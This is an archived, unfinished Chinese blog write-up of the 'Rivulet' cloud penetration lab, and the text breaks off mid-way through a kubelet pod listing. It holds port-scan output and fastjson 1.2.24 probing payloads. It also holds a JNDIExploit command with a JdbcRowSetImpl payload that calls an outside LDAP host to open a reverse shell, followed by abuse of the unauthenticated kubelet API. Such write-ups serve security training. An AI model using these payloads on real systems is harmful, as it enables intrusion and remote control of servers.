---
title: 春秋云境 Rivulet（未完成）
author: C1oudfL0w0
blog_name: 雲流のLowest World
blog_url: https://c1oudfl0w0.github.io/blog/
source_url: https://c1oudfl0w0.github.io/blog/2026/04/24/%E6%98%A5%E7%A7%8B%E4%BA%91%E5%A2%83-Rivulet
published_at: '2026-04-24'
archived_at: '2027-01-01'
category: 06-cloud-container
tags:
- 春秋云境
summary: 漏洞提权、特权容器、信息泄露、域渗透 参考： <https://mp.weixin.qq.com/s/Alz-DFfAbJUQWNm1qmsNgQ> 尝试打 k8s 2379 需要证书，10250 没权限 8080 的 web
  服务可以直接无帐密登录进去，进去有这么一段话 进去是一个 create post，抓包发现是...
license: 版权归原作者所有
content_hash: sha256:03636fd742df28cf9a4045e35bed2b9ed6b149af8ae51faf60ae50667b0031bd
---

> **原文标题**：春秋云境 Rivulet（未完成）
> **作者 / 博客**：C1oudfL0w0（[雲流のLowest World](https://c1oudfl0w0.github.io/blog/)）
> **原文链接**：<https://c1oudfl0w0.github.io/blog/2026/04/24/%E6%98%A5%E7%A7%8B%E4%BA%91%E5%A2%83-Rivulet>
> **发布日期**：2026-04-24 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 前言

漏洞提权、特权容器、信息泄露、域渗透

参考： <https://mp.weixin.qq.com/s/Alz-DFfAbJUQWNm1qmsNgQ>

---

# 外网

## 信息收集

```bash
[-] start ping
 {icmp} 121.89.86.15    up
[*] live Hosts num: 1
 121.89.86.15: [22 2379 2380 6443 8080 10250 10251 10252]
[*] alive ports len is: 8
[*] start vulscan
[*] WebTitle http://121.89.86.15:10251 code:404 len:19     title:None
[*] WebTitle http://121.89.86.15:10252 code:404 len:19     title:None
[*] WebTitle https://121.89.86.15:10250 code:200 len:104    title:None
[*] WebTitle https://121.89.86.15:6443 code:403 len:233    title:None
已完成 0/8 [-] webtitle https://121.89.86.15:2379 Get "https://121.89.86.15:2379": remote error: tls: bad certificate
已完成 1/8 [-] webtitle https://121.89.86.15:2380 Get "https://121.89.86.15:2380": remote error: tls: bad certificate
[*] WebTitle http://121.89.86.15:8080  code:302 len:0      title:None 跳转url: http://121.89.86.15:8080/login;jsessionid=10D577817821DAF086B62F031E19765A
[*] WebTitle http://121.89.86.15:8080/login;jsessionid=10D577817821DAF086B62F031E19765A code:400 len:277    title:None
已完成 2/8 [-] webtitle https://121.89.86.15:8080/login;jsessionid=10D577817821DAF086B62F031E19765A Get "https://121.89.86.15:8080/login;jsessionid=10D577817821DAF086B62F031E19765A": http: server gave HTTP response to HTTPS client
```

尝试打 k8s

```bash
❯ curl -k https://121.89.86.15:2379/v2/keys/registry/secrets/default\?recursive\=true
curl: (35) LibreSSL/3.3.6: error:1401E412:SSL routines:CONNECT_CR_FINISHED:sslv3 alert bad certificate

❯ curl -k https://121.89.86.15:10250/pods
<h1>403 Forbidden</h1>
Access denied by nginx whitelist.
<br>
Please access via the correct IP address.
```

2379 需要证书，10250 没权限

8080 的 web 服务可以直接无帐密登录进去，进去有这么一段话

```txt
Hello User - Admin

Welcome to the "My" forum. We hope you can find the knowledge and assistance you need here.
flaghunt2 - admin

hello_json_file
```

进去是一个 create post，抓包发现是传入 json，创建成功返回 302，失败返回 500

## fastjson

使用 fastjson 探测

测试 dnslog

```json
{
  "content":{"@type":"java.net.Inet4Address","val":"dnslog.com"}
}
```

posts 返回 `dnslog.com/13.223.25.84`，但是 dnslog 端没接收到记录

```json
{
  "title": {"@type": "com.sun.rowset.JdbcRowSetImpl"}
}
```

posts 返回 `com.sun.rowset.JdbcRowSetImpl@64afa2de`，说明 fastjson 版本是 1.2.24

探测类

```json
{
  "title": {
    "@type": "java.lang.Character"{
  "@type": "java.lang.Class",
  "val": "org.apache.tomcat.dbcp.dbcp.BasicDataSource"
}}
```

返回 500 则说明存在这个包，测试结果：

```json
org.apache.catalina.startup.Tomcat
org.springframework.web.bind.annotation.RequestMapping
com.sun.org.apache.bcel.internal.util.ClassLoader
com.sun.rowset.JdbcRowSetImpl
```

只有 bcel 和 jdbc，但是 bcel 缺少 org.apache.tomcat 包打不了

尝试直接用 JNDIExploit 打

```bash
java -jar JNDIExploit-1.3-SNAPSHOT.jar -i 101.34.249.170 -l 21389 -p 22222 > 1.log 2>&1 &
```

```json
{
  "title": "1",
  "content": {"a":
  {"@type":"java.lang.Class","val":"com.sun.rowset.JdbcRowSetImpl"},"b":
  {"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://101.34.249.170:21389/Basic/ReverseShell/101.34.249.170/23333","autoCommit":true}
  }
}
```

拿到 shell

---

# 172.17.0.2 - k8s 容器

## 内网信息收集

```bash
root@52a205b59ba8:/tmp# ip a
ip a
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
4: eth0@if5: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP group default
    link/ether 02:42:ac:11:00:02 brd ff:ff:ff:ff:ff:ff
    inet 172.17.0.2/16 brd 172.17.255.255 scope global eth0
       valid_lft forever preferred_lft forever
root@52a205b59ba8:/tmp# ./fs64 -t 172.17.0.2/24 -p 1-65535 -nobr
./fs64 -t 172.17.0.2/24 -p 1-65535 -nobr
[*] fs Tools version v0.0.2, Modified from fscan, Powered P001water

[*] start_Live_scan
 {icmp} 172.17.0.1      up
 {icmp} 172.17.0.2      up
[*] live Hosts num: 2
 172.17.0.1: [22 8080 10250 10251 10252]
 172.17.0.2: [8080]
[*] alive ports len is: 6
[*] start vulscan
[*] WebTitle http://172.17.0.1:8080    code:302 len:0      title:None 跳转url: http://172.17.0.1:8080/login;jsessionid=A3A43D2CE0DF034ABB8E352FC4765319
[*] WebTitle http://172.17.0.1:10252   code:404 len:19     title:None
[*] WebTitle https://172.17.0.1:10250  code:404 len:19     title:None
[*] WebTitle http://172.17.0.1:10251   code:404 len:19     title:None
[*] WebTitle http://172.17.0.2:8080    code:302 len:0      title:None 跳转url: http://172.17.0.2:8080/login;jsessionid=8CF2383B863F58D7E1297A824535670A
[*] WebTitle http://172.17.0.2:8080/login;jsessionid=8CF2383B863F58D7E1297A824535670A code:400 len:277    title:None
[*] WebTitle http://172.17.0.1:8080/login;jsessionid=A3A43D2CE0DF034ABB8E352FC4765319 code:400 len:277    title:None
已完成 1/6 [-] webtitle https://172.17.0.1:8080/login;jsessionid=A3A43D2CE0DF034ABB8E352FC4765319 Get "https://172.17.0.1:8080/login;jsessionid=A3A43D2CE0DF034ABB8E352FC4765319": http: server gave HTTP response to HTTPS client
已完成 2/6 [-] webtitle https://172.17.0.2:8080/login;jsessionid=8CF2383B863F58D7E1297A824535670A Get "https://172.17.0.2:8080/login;jsessionid=8CF2383B863F58D7E1297A824535670A": http: server gave HTTP response to HTTPS client
[+] 已完成 6/6
[-] Scan over, fs exit
```

当前 shell 是在 k8s 的容器内，先代理出来

## k8s 未授权

然后访问 <https://172.17.0.1:10250/>

发现可以访问，访问 /pods 获取集群的详细信息

```json
{
  "kind": "PodList",
  "apiVersion": "v1",
  "metadata": {

  },
  "items": [
    {
      "metadata": {
        "name": "etcd-web",
        "namespace": "kube-system",
        "selfLink": "/api/v1/namespaces/kube-system/pods/etcd-web",
        "uid": "5a5c733754817033fbac18a841a4281f",
        "creationTimestamp": null,
        "labels": {
          "component": "etcd",
          "tier": "control-plane"
        },
        "annotations": {
          "kubernetes.io/config.hash": "5a5c733754817033fbac18a841a4281f",
          "kubernetes.io/config.seen": "2026-07-14T20:52:53.978329845Z",
          "kubernetes.io/config.source": "file"
        }
      },
      "spec": {
        "volumes": [
          {
            "name": "etcd-certs",
            "hostPath": {
              "path": "/etc/kubernetes/pki/etcd",
              "type": "DirectoryOrCreate"
            }
          },
          {
            "name": "etcd-data",
            "hostPath": {
              "path": "/var/lib/etcd",
              "type": "DirectoryOrCreate"
            }
          }
        ],
        "containers": [
          {
            "name": "etcd",
            "image": "registry.aliyuncs.com/google_containers/etcd:3.3.15-0",
            "command": [
              "etcd",
              "--advertise-client-urls=https://192.168.1.56:2379",
              "--cert-file=/etc/kubernetes/pki/etcd/server.crt",
              "--client-cert-auth=true",
              "--data-dir=/var/lib/etcd",
              "--initial-advertise-peer-urls=https://192.168.1.56:2380",
              "--initial-cluster=web=https://192.168.1.56:2380",
              "--key-file=/etc/kubernetes/pki/etcd/server.key",
              "--listen-client-urls=https://127.0.0.1:2379,https://192.168.1.56:2379",
              "--listen-metrics-urls=http://127.0.0.1:2381",
              "--listen-peer-urls=https://192.168.1.56:2380",
              "--name=web",
              "--peer-cert-file=/etc/kubernetes/pki/etcd/peer.crt",
              "--peer-client-cert-auth=true",
              "--peer-key-file=/etc/kubernetes/pki/etcd/peer.key",
              "--peer-trusted-ca-file=/etc/kubernetes/pki/etcd/ca.crt",
              "--snapshot-count=10000",
              "--trusted-ca-file=/etc/kubernetes/pki/etcd/ca.crt"
            ],
            "resources": {

            },
            "volumeMounts": [
              {
                "name": "etcd-data",
                "mountPath": "/var/lib/etcd"
              },
              {
                "name": "etcd-certs",
                "mountPath": "/etc/kubernetes/pki/etcd"
              }
            ],
            "livenessProbe": {
              "httpGet": {
                "path": "/health",
                "port": 2381,
                "host": "127.0.0.1",
                "scheme": "HTTP"
              },
              "initialDelaySeconds": 15,
              "timeoutSeconds": 15,
              "periodSeconds": 10,
              "successThreshold": 1,
              "failureThreshold": 8
            },
            "terminationMessagePath": "/dev/termination-log",
            "terminationMessagePolicy": "File",
            "imagePullPolicy": "IfNotPresent"
          }
        ],
        "restartPolicy": "Always",
        "terminationGracePeriodSeconds": 30,
        "dnsPolicy": "ClusterFirst",
        "nodeName": "web",
        "hostNetwork": true,
        "securityContext": {

        },
        "schedulerName": "default-scheduler",
        "tolerations": [
          {
            "operator": "Exists",
            "effect": "NoExecute"
          }
        ],
        "priorityClassName": "system-cluster-critical",
        "enableServiceLinks": true
      },
      "status": {
        "phase": "Running",
        "conditions": [
          {
            "type": "Initialized",
            "status": "True",
            "lastProbeTime": null,
            "lastTransitionTime": "2026-07-14T12:53:15Z"
          },
          {
            "type": "Ready",
            "status": "True",
            "lastProbeTime": null,
            "lastTransitionTime": "2026-07-14T12:53:19Z"
          },
          {
            "type": "ContainersReady",
            "status": "True",
            "lastProbeTime": null,
            "lastTransitionTime": "2026-07-14T12:53:19Z"
          },
          {
            "type": "PodScheduled",
            "status": "True",
            "lastProbeTime": null,
            "lastTransitionTime": "2026-07-14T12:53:15Z"
          }
        ],
        "hostIP": "192.168.1.56",
        "podIP": "192.168.1.56",
        "podIPs": [
          {
            "ip": "192.168.1.56"
          }
        ],
        "startTime": "2026-07-14T12:53:15Z",
        "containerStatuses": [
          {
            "name": "etcd",
            "state": {
              "running": {
                "startedAt": "2026-07-14T12:53:19Z"
              }
            },
            "lastState": {
              "terminated": {
                "exitCode": 255,
                "reason": "Error",
                "startedAt": "2026-04-17T17:26:41Z",
                "finishedAt": "2026-07-14T20:52:51Z",
                "containerID": "docker://bd6a3baebedcef40afb60505307135c3fcbc18f108db1ac5b6c030b74c3d7e83"
              }
            },
            "ready": true,
            "restartCount": 9,
            "image": "registry.aliyuncs.com/google_containers/etcd:3.3.15-0",
            "imageID": "docker-pullable://registry.aliyuncs.com/google_containers/etcd@sha256:12c2c5e5731c3bcd56e6f1c05c0f9198b6f06793fa7fca2fb43aab9622dc4afa",
            "containerID": "docker://d84b0d4cda377d68cfe9b04faa7cec0193fae246f62d539b30335f9e30896f22",
            "started": true
          }
        ],
        "qosClass": "BestEffort"
      }
    },
    {
      "metadata": {
        "name": "kube-apiserver-web",
        "namespace": "kube-system",
        "selfLink": "/api/v1/namespaces/kube-system/pods/kube-apiserver-web",
        "uid": "b269709cbe90ff42cbcdc86d9df1e59c",
        "creationTimestamp": null,
        "labels": {
          "component": "kube-apiserver",
          "tier": "control-plane"
        },
        "annotations": {
          "kubernetes.io/config.hash": "b269709cbe90ff42cbcdc86d9df1e59c",
          "kubernetes.io/config.seen": "2026-07-14T20:52:53.978340266Z",
          "kubernetes.io/config.source": "file"
        }
      },
      "spec": {
        "volumes": [
          {
            "name": "ca-certs",
            "hostPath": {
              "path": "/etc/ssl/certs",
              "type": "DirectoryOrCreate"
            }
          },
          {
            "name": "etc-ca-certificates",
            "hostPath": {
              "path": "/etc/ca-certificates",
              "type": "DirectoryOrCreate"
            }
          },
          {
            "name": "k8s-certs",
            "hostPath": {
              "path": "/etc/kubernetes/pki",
              "type": "DirectoryOrCreate"
            }
          },
          {
            "name": "usr-local-share-ca-certificates",
            "hostPath": {
              "path": "/usr/local/share/ca-certificates",
              "type": "DirectoryOrCreate"
            }
          },
          {
            "name": "usr-share-ca-certificates",
            "hostPath": {
              "path": "/usr/share/ca-certificates",
              "type": "DirectoryOrCreate"
            }
          }
        ],
        "containers": [
          {
            "name": "kube-apiserver",
            "image": "registry.aliyuncs.com/google_containers/kube-apiserver:v1.16.5",
            "command": [
              "kube-apiserver",
              "--advertise-address=192.168.1.56",
              "--allow-privileged=true",
              "--authorization-mode=Node,RBAC",
              "--bind-address=192.168.1.56",
              "--client-ca-file=/etc/kubernetes/pki/ca.crt",
              "--enable-admission-plugins=NodeRestriction",
              "--enable-bootstrap-token-auth=true",
              "--etcd-cafile=/etc/kubernetes/pki/etcd/ca.crt",
              "--etcd-certfile=/etc/kubernetes/pki/apiserver-etcd-client.crt",
              "--etcd-keyfile=/etc/kubernetes/pki/apiserver-etcd-client.key",
              "--etcd-servers=https://127.0.0.1:2379",
              "--insecure-port=0",
              "--kubelet-client-certificate=/etc/kubernetes/pki/apiserver-kubelet-client.crt",
              "--kubelet-client-key=/etc/kubernetes/pki/apiserver-kubelet-client.key",
              "--kubelet-preferred-address-types=InternalIP,ExternalIP,Hostname",
              "--proxy-client-cert-file=/etc/kubernetes/pki/front-proxy-client.crt",
              "--proxy-client-key-file=/etc/kubernetes/pki/front-proxy-client.key",
              "--requestheader-allowed-names=front-proxy-client",
              "--requestheader-client-ca-file=/etc/kubernetes/pki/front-proxy-ca.crt",
              "--requestheader-extra-headers-prefix=X-Remote-Extra-",
              "--requestheader-group-headers=X-Remote-Group",
              "--requestheader-username-headers=X-Remote-User",
              "--secure-port=6443",
              "--service-account-key-file=/etc/kubernetes/pki/sa.pub",
              "--service-cluster-ip-range=10.96.0.0/12",
              "--tls-cert-file=/etc/kubernetes/pki/apiserver.crt",
              "--tls-private-key-file=/etc/kubernetes/pki/apiserver.key"
            ],
            "resources": {
              "requests": {
                "cpu": "250m"
              }
            },
            "volumeMounts": [
              {
                "name": "ca-certs",
                "readOnly": true,
                "mountPath": "/etc/ssl/certs"
              },
              {
                "name": "etc-ca-certificates",
                "readOnly": true,
                "mountPath": "/etc/ca-certificates"
              },
              {
                "name": "k8s-certs",
                "readOnly": true,
                "mountPath": "/etc/kubernetes/pki"
              },
              {
                "name": "usr-local-share-ca-certificates",
                "readOnly": true,
                "mountPath": "/usr/local/share/ca-certificates"
              },
              {
                "name": "usr-share-ca-certificates",
                "readOnly": true,
                "mountPath": "/usr/share/ca-certificates"
              }
            ],
            "livenessProbe": {
              "httpGet": {
                "path": "/healthz",
                "port": 6443,
                "host": "192.168.1.56",
                "scheme": "HTTPS"
              },
              "initialDelaySeconds": 15,
              "timeoutSeconds": 15,
              "periodSeconds": 10,
              "successThreshold": 1,
              "failureThreshold": 8
            },
            "terminationMessagePath": "/dev/termination-log",
            "terminationMessagePolicy": "File",
            "imagePullPolicy": "IfNotPresent"
          }
        ],
        "restartPolicy": "Always",
        "terminationGracePeriodSeconds": 30,
        "dnsPolicy": "ClusterFirst",
        "nodeName": "web",
        "hostNetwork": true,
        "securityContext": {

        },
        "schedulerName": "default-scheduler",
        "tolerations": [
          {
            "operator": "Exists",
            "effect": "NoExecute"
          }
        ],
        "priorityClassName": "system-cluster-critical",
        "enableServiceLinks": true
      },
      "status": {
        "phase": "Running",
        "conditions": [
          {
            "type": "Initialized",
            "status": "True",
            "lastProbeTime": null,
            "lastTransitionTime": "2026-07-14T12:53:15Z"
          },
          {
            "type": "Ready",
            "status": "True",
            "lastProbeTime": null,
            "lastTransitionTime": "2026-07-14T12:53:19Z"
          },
          {
            "type": "ContainersReady",
            "status": "True",
            "lastProbeTime": null,
            "lastTransitionTime": "2026-07-14T12:53:19Z"
          },
          {
            "type": "PodScheduled",
            "status": "True",
            "lastProbeTime": null,
            "lastTransitionTime": "2026-07-14T12:53:15Z"
          }
        ],
        "hostIP": "192.168.1.56",
        "podIP": "192.168.1.56",
        "podIPs": [
          {
            "ip": "192.168.1.56"
          }
        ],
        "startTime": "2026-07-14T12:53:15Z",
        "containerStatuses": [
          {
            "name": "kube-apiserver",
            "state": {
              "running": {
                "startedAt": "2026-07-14T12:53:19Z"
              }
            },
            "lastState": {
              "terminated": {
                "exitCode": 255,
                "reason": "Error",
                "startedAt": "2026-04-17T17:26:41Z",
                "finishedAt": "2026-07-14T20:52:51Z",
                "containerID": "docker://91466a17b6887e674e4a083a273f9e2ea766b0d3230d3e6bd9a2f8fd72cb4267"
              }
            },
            "ready": true,
            "restartCount": 9,
            "image": "registry.aliyuncs.com/google_containers/kube-apiserver:v1.16.5",
            "imageID": "docker-pullable://registry.aliyuncs.com/google_containers/kube-apiserver@sha256:1ec8f8d41f67f3263b86d71f3a7d3d925b2458dd14292baecfbdf18c234a1855",
            "containerID": "docker://849401ada69203e740b441e6fdca9228f1ad2ede5d1d61fd1d14c044d48de7e3",
            "started": true
          }
        ],
        "qosClass": "Burstable"
      }
    },
    {
      "metadata": {
        "name": "kube-controller-manager-web",
        "namespace": "kube-system",
        "selfLink": "/api/v1/namespaces/kube-system/pods/kube-controller-manager-web",
        "uid": "f50eab22113ed55f640ed65722a1b225",
        "creationTimestamp": null,
        "labels": {
          "component": "kube-controller-manager",
          "tier": "control-plane"
        },
        "annotations": {
          "kubernetes.io/config.hash": "f50eab22113ed55f640ed65722a1b225",
          "kubernetes.io/config.seen": "2026-07-14T20:52:53.978343406Z",
          "kubernetes.io/config.source": "file"
        }
      },
      "spec": {
        "volumes": [
          {
            "name": "ca-certs",
            "hostPath": {
              "path": "/etc/ssl/certs",
              "type": "DirectoryOrCreate"
            }
          },
          {
            "name": "etc-ca-certificates",
            "hostPath": {
              "path": "/etc/ca-certificates",
              "type": "DirectoryOrCreate"
            }
          },
          {
            "name": "flexvolume-dir",
            "hostPath": {
              "path": "/usr/libexec/kubernetes/kubelet-plugins/volume/exec",
              "type": "DirectoryOrCreate"
            }
          },
          {
            "name": "k8s-certs",
            "hostPath": {
              "path": "/etc/kubernetes/pki",
              "type": "DirectoryOrCreate"
            }
          },
          {
            "name": "kubeconfig",
            "hostPath": {
              "path": "/etc/kubernetes/controller-manager.conf",
              "type": "FileOrCreate"
            }
          },
          {
            "name": "usr-local-share-ca-certificates",
            "hostPath": {
              "path": "/usr/local/share/ca-certificates",
              "type": "DirectoryOrCreate"
            }
          },
          {
            "name": "usr-share-ca-certificates",
            "hostPath": {
              "path": "/usr/share/ca-certificates",
              "type": "DirectoryOrCreate"
            }
          }
        ],
        "containers": [
          {
            "name": "kube-controller-manager",
            "image": "registry.aliyuncs.com/google_containers/kube-controller-manager:v1.16.5",
            "command": [
              "kube-controller-manager",
              "--allocate-node-cidrs=true",
              "--authentication-kubeconfig=/etc/kubernetes/controller-manager.conf",
              "--authorization-kubeconfig=/etc/kubernetes/controller-manager.conf",
              "--bind-address=127.0.0.1",
              "--client-ca-file=/etc/kubernetes/pki/ca.crt",
              "--cluster-cidr=10.244.0.0/16",
              "--cluster-signing-cert-file=/etc/kubernetes/pki/ca.crt",
              "--cluster-signing-key-file=/etc/kubernetes/pki/ca.key",
              "--controllers=*,bootstrapsigner,tokencleaner",
              "--kubeconfig=/etc/kubernetes/controller-manager.conf",
              "--leader-elect=true",
              "--node-cidr-mask-size=24",
              "--requestheader-client-ca-file=/etc/kubernetes/pki/front-proxy-ca.crt",
              "--root-ca-file=/etc/kubernetes/pki/ca.crt",
              "--service-account-private-key-file=/etc/kubernetes/pki/sa.key",
              "--service-cluster-ip-range=10.96.0.0/12",
              "--use-service-account-credentials=true"
            ],
            "resources": {
              "requests": {
                "cpu": "200m"
              }
            },
            "volumeMounts": [
              {
                "name": "ca-certs",
                "readOnly": true,
                "mountPath": "/etc/ssl/certs"
              },
              {
                "name": "etc-ca-certificates",
                "readOnly": true,
                "mountPath": "/etc/ca-certificates"
              },
              {
                "name": "flexvolume-dir",
                "mountPath": "/usr/libexec/kubernetes/kubelet-plugins/volume/exec"
              },
              {
                "name": "k8s-certs",
                "readOnly": true,
                "mountPath": "/etc/kubernetes/pki"
              },
              {
                "name": "kubeconfig",
                "readOnly": true,
                "mountPath": "/etc/kubernetes/controller-manager.conf"
              },
              {
                "name": "usr-local-share-ca-certificates",
                "readOnly": true,
                "mountPath": "/usr/local/share/ca-certificates"
              },
              {
                "name": "usr-share-ca-certificates",
                "readOnly": true,
                "mountPath": "/usr/share/ca-certificates"
              }
            ],
            "livenessProbe": {
              "httpGet": {
                "path": "/healthz",
                "port": 10252,
                "host": "127.0.0.1",
                "scheme": "HTTP"
              },
              "initialDelaySeconds": 15,
              "timeoutSeconds": 15,
              "periodSeconds": 10,
              "successThreshold": 1,
              "failureThreshold": 8
            },
            "terminationMessagePath": "/dev/termination-log",
            "terminationMessagePolicy": "File",
            "imagePullPolicy": "IfNotPresent"
          }
        ],
        "restartPolicy": "Always",
        "terminationGracePeriodSeconds": 30,
        "dnsPolicy": "ClusterFirst",
        "nodeName": "web",
        "hostNetwork": true,
        "securityContext": {

        },
        "schedulerName": "default-scheduler",
        "tolerations": [
          {
            "operator": "Exists",
            "effect": "NoExecute"
          }
        ],
        "priorityClassName": "system-cluster-critical",
        "enableServiceLinks": true
      },
      "status": {
        "phase": "Running",
        "conditions": [
          {
            "type": "Initialized",
            "status": "True",
            "lastProbeTime": null,
            "lastTransitionTime": "2026-07-14T12:53:15Z"
          },
          {
            "type": "Ready",
            "status": "True",
            "lastProbeTime": null,
            "lastTransitionTime": "2026-07-14T12:53:19Z"
          },
          {
            "type": "ContainersReady",
            "status": "True",
            "lastProbeTime": null,
            "lastTransitionTime": "2026-07-14T12:53:19Z"
          },
          {
            "type": "PodScheduled",
            "status": "True",
            "lastProbeTime": null,
            "lastTransitionTime": "2026-07-14T12:53:15Z"
          }
        ],
        "hostIP": "192.168.1.56",
        "podIP": "192.168.1.56",
        "podIPs": [
          {
            "ip": "192.168.1.56"
          }
        ],
        "startTime": "2026-07-14T12:53:15Z",
        "containerStatuses": [
          {
            "name": "kube-controller-manager",
            "state": {
              "running": {
                "startedAt": "2026-07-14T12:53:19Z"
              }
            },
            "lastState": {
              "terminated": {
                "exitCode": 255,
                "reason": "Error",
                "startedAt": "2026-04-17T17:26:41Z",
                "finishedAt": "2026-07-14T20:52:51Z",
                "containerID": "docker://4eee9f10e7ece666912c13a858bdeb31e58820e645c003a4734c8ce4766f2beb"
              }
            },
            "ready": true,
            "restartCount": 9,
            "image": "registry.aliyuncs.com/google_containers/kube-controller-manager:v1.16.5",
            "imageID": "docker-pullable://registry.aliyuncs.com/google_containers/kube-controller-manager@sha256:d807554df171ba4f3b56aa2a63c2ef5b56af095fd7aebdeafedbbfcda5275d10",
            "containerID": "docker://7dd8dc98a20a962ee33a042dd1fe390453d02e891c0c6b894881d056e46e025d",
            "started": true
          }
        ],
        "qosClass": "Burstable"
      }
    },
    {
      "metadata": {
        "name": "kube-scheduler-web",
        "namespace": "kube-system",
        "selfLink": "/api/v1/namespaces/kube-system/pods/kube-scheduler-web",
        "uid": "2a528eea0130758e2a9e516b17b74d35",
        "creationTimestamp": null,
        "labels": {
          "component": "kube-scheduler",
          "tier": "control-plane"
        },
        "annotations": {
          "kubernetes.io/config.hash": "2a528eea0130758e2a9e516b17b74d35",
          "kubernetes.io/config.seen": "2026-07-14T20:52:53.978346432Z",
          "kubernetes.io/config.source": "file"
        }
      },
      "spec": {
        "volumes": [
          {
            "name": "kubeconfig",
            "hostPath": {
              "path": "/etc/kubernetes/scheduler.conf",
              "type": "FileOrCreate"
            }
          }
        ],
        "containers": [
          {
            "name": "kube-scheduler",
            "image": "registry.aliyuncs.com/google_containers/kube-scheduler:v1.16.5",
            "command": [
              "kube-scheduler",
              "--authentication-kubeconfig=/etc/kubernetes/scheduler.conf",
              "--authorization-kubeconfig=/etc/kubernetes/scheduler.conf",
              "--bind-address=127.0.0.1",
              "--kubeconfig=/etc/kubernetes/scheduler.conf",
              "--leader-elect=true"
            ],
            "resources": {
              "requests": {
                "cpu": "100m"
              }
            },
            "volumeMounts": [
              {
                "name": "kubeconfig",
                "readOnly": true,
                "mountPath": "/etc/kubernetes/scheduler.conf"
              }
            ],
            "livenessProbe": {
              "httpGet": {
                "path": "/healthz",
                "port": 10251,
                "host": "127.0.0.1",
                "scheme": "HTTP"
              },
              "initialDelaySeconds": 15,
              "timeoutSeconds": 15,
              "periodSeconds": 10,
              "successThreshold": 1,
              "failureThreshold": 8
            },
            "terminationMessagePath": "/dev/termination-log",
            "terminationMessagePolicy": "File",
            "imagePullPolicy": "IfNotPresent"
          }
        ],
        "restartPolicy": "Always",
        "terminationGracePeriodSeconds": 30,
        "dnsPolicy": "ClusterFirst",
        "nodeName": "web",
        "hostNetwork": true,
        "securityContext": {

        },
        "schedulerName": "default-scheduler",
        "tolerations": [
          {
            "operator": "Exists",
            "effect": "NoExecute"
          }
        ],
        "priorityClassName": "system-cluster-critical",
        "enableServiceLinks": true
      },
      "status": {
        "phase": "Running",
        "conditions": [
          {
            "type": "Initialized",
            "status": "True",
            "lastProbeTime": null,
            "lastTransitionTime": "2026-07-14T12:53:15Z"
          },
          {
            "type": "Ready",
            "status": "True",
            "lastProbeTime": null,
            "lastTransitionTime": "2026-07-14T12:53:19Z"
          },
          {
            "type": "ContainersReady",
            "status": "True",
            "lastProbeTime": null,
            "lastTransitionTime": "2026-07-14T12:53:19Z"
          },
          {
            "type": "PodScheduled",
            "status": "True",
            "lastProbeTime": null,
            "lastTransitionTime": "2026-07-14T12:53:15Z"
          }
        ],
        "hostIP": "192.168.1.56",
        "podIP": "192.168.1.56",
        "podIPs": [
          {
            "ip": "192.168.1.56"
          }
        ],
        "startTime": "2026-07-14T12:53:15Z",
        "containerStatuses": [
          {
            "name": "kube-scheduler",
            "state": {
              "running": {
                "startedAt": "2026-07-14T12:53:19Z"
              }
            },
            "lastState": {
              "terminated": {
                "exitCode": 255,
                "reason": "Error",
                "startedAt": "2026-04-17T17:26:41Z",
                "finishedAt": "2026-07-14T20:52:51Z",
                "containerID": "docker://69cd8f48ef273a80a2c5b5af45692978bd34b1bf4e701c5babf1ce8f21669ab2"
              }
            },
            "ready": true,
            "restartCount": 10,
            "image": "registry.aliyuncs.com/google_containers/kube-scheduler:v1.16.5",
            "imageID": "docker-pullable://registry.aliyuncs.com/google_containers/kube-scheduler@sha256:8f20c90afce972ae51acaf425b7bdb6445f54168b52ea311b2b89adf5db1acac",
            "containerID": "docker://de62d9074449ec26053a09c474da65e1f93065958572d743cc4c269306a771fe",
            "started": true
          }
        ],
        "qosClass": "Burstable"
      }
    },
    {
      "metadata": {
        "name": "kube-flannel-ds-7tjnc",
        "generateName": "kube-flannel-ds-",
        "namespace": "kube-flannel",
        "selfLink": "/api/v1/namespaces/kube-flannel/pods/kube-flannel-ds-7tjnc",
        "uid": "2ee99dbf-5741-48d2-83b3-666f1789f702",
        "resourceVersion": "6975",
        "creationTimestamp": "2026-04-16T07:57:47Z",
        "labels": {
          "app": "flannel",
          "controller-revision-hash": "5c766884b",
          "pod-template-generation": "1"
        },
        "annotations": {
          "kubernetes.io/config.seen": "2026-07-14T12:53:24.697708952Z",
          "kubernetes.io/config.source": "api"
        },
        "ownerReferences": [
          {
            "apiVersion": "apps/v1",
            "kind": "DaemonSet",
            "name": "kube-flannel-ds",
            "uid": "f0fea1f7-3b34-4f8f-bbd2-e95836da73e9",
            "controller": true,
            "blockOwnerDeletion": true
          }
        ]
      },
      "spec": {
        "volumes": [
          {
            "name": "flannel-cfg",
            "configMap": {
              "name": "kube-flannel-cfg",
              "defaultMode": 420
            }
          },
          {
            "name": "cni",
            "hostPath": {
              "path": "/etc/cni/net.d",
              "type": ""
            }
          },
          {
            "name": "flannel-token-wxz9b",
            "secret": {
              "secretName": "flannel-token-wxz9b",
              "defaultMode": 420
            }
          }
        ],
        "containers": [
          {
            "name": "kube-flannel",
            "image": "quay.io/coreos/flannel:v0.11.0-amd64",
            "command": [
              "/opt/bin/flanneld"
            ],
            "args": [
              "--ip-masq",
              "--kube-subnet-mgr"
            ],
            "env": [
              {
                "name": "POD_NAME",
                "valueFrom": {
                  "fieldRef": {
                    "apiVersion": "v1",
                    "fieldPath": "metadata.name"
                  }
                }
              },
              {
                "name": "POD_NAMESPACE",
                "valueFrom": {
                  "fieldRef": {
                    "apiVersion": "v1",
                    "fieldPath": "metadata.namespace"
                  }
                }
              }
            ],
            "resources": {

            },
            "volumeMounts": [
              {
                "name": "flannel-cfg",
                "mountPath": "/etc/kube-flannel"
              },
              {
                "name": "cni",
                "mountPath": "/etc/cni/net.d"
              },
              {
                "name": "flannel-token-wxz9b",
                "readOnly": true,
                "mountPath": "/var/run/secrets/kubernetes.io/serviceaccount"
              }
            ],
            "terminationMessagePath": "/dev/termination-log",
            "terminationMessagePolicy": "File",
            "imagePullPolicy": "IfNotPresent",
            "securityContext": {
              "privileged": true
            }
          }
        ],
